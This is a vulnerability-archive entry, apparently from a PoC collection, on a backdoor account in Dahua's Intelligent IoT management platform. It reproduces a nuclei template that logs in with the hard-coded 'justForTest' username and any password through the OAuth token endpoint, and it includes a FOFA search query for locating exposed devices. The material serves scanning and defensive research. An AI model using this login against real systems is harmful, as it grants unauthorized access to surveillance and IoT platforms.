---
title: 'dahua-icc-backdoor-user: Dahua Intelligent IoT - Information Disclosure'
cve: ''
severity: 高危
type: ''
vendor: 大华
product: Dahua Intelligent IoT
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/dahua/dahua-icc-backdoor-user.yaml
biupoc_url: https://poc.biu.life/ti/ffE-QvQbxt640mEWh7LVvn2FeADAPPX59hpd4Jsq_6iO6-YhszGZGYxZAVdZuvAgcqo_HI_5kSsLurI2hZWfU9jBr2DjtlsPH50w-KLxY3KISIKeq_495DMi
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/dahua/dahua-icc-backdoor-user.yaml
- https://s4e.io/tools/dahua-intelligent-iot-information-disclosure-vulnerability-detection-scanner
---

# dahua-icc-backdoor-user: Dahua Intelligent IoT - Information Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ffE-QvQbxt640mEWh7LVvn2FeADAPPX59hpd4Jsq_6iO6-YhszGZGYxZAVdZuvAgcqo_HI_5kSsLurI2hZWfU9jBr2DjtlsPH50w-KLxY3KISIKeq_495DMi) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Dahua Intelligent IoT
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

There is a vulnerability in the user login interface /evo-apigw/evo-oauth/oauth/token of Zhejiang Dahua Technology Co., Ltd. Intelligent IoT Integrated Management Platform. Users can successfully log in to the platform using justForTest/any password, causing information leakage.

## PoC

```yaml
id: dahua-icc-backdoor-user

info:
  name: Dahua Intelligent IoT - Information Disclosure
  author: DhiyaneshDk
  severity: high
  description: |
    There is a vulnerability in the user login interface /evo-apigw/evo-oauth/oauth/token of Zhejiang Dahua Technology Co., Ltd. Intelligent IoT Integrated Management Platform. Users can successfully log in to the platform using justForTest/any password, causing information leakage.
  metadata:
    verified: true
    max-request: 1
    fofa-query: icon_hash="-1935899595"body="*客户端会小于800*"
  tags: dahua,exposure,backdoor,bypass,vuln

http:
  - raw:
      - |
        POST /evo-apigw/evo-oauth/oauth/token HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        username=justForTest&password=1&grant_type=password&client_id=web_client&client_secret=web_client&public_key=

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"success":'
          - '"access_token":'
          - '"token_type":'
          - 'magicId'
        condition: and

      - type: word
        part: header
        words:
          - 'application/json'
# digest: 4b0a00483046022100d9fa8f4cc82aad6bc968fea2327a40c16b8f9c6f8cb7ab6a9baa8e5b79877e3d022100caf7e9388c45662cbf7e0e195b45a6a97168bb351706374fc27304f5f99c395e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_dahua-icc-backdoor-user-dahua-intelligent-iot-information-disclosure.yaml`](../../pocs/2025/2025_dahua-icc-backdoor-user-dahua-intelligent-iot-information-disclosure.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/dahua/dahua-icc-backdoor-user.yaml
- https://s4e.io/tools/dahua-intelligent-iot-information-disclosure-vulnerability-detection-scanner
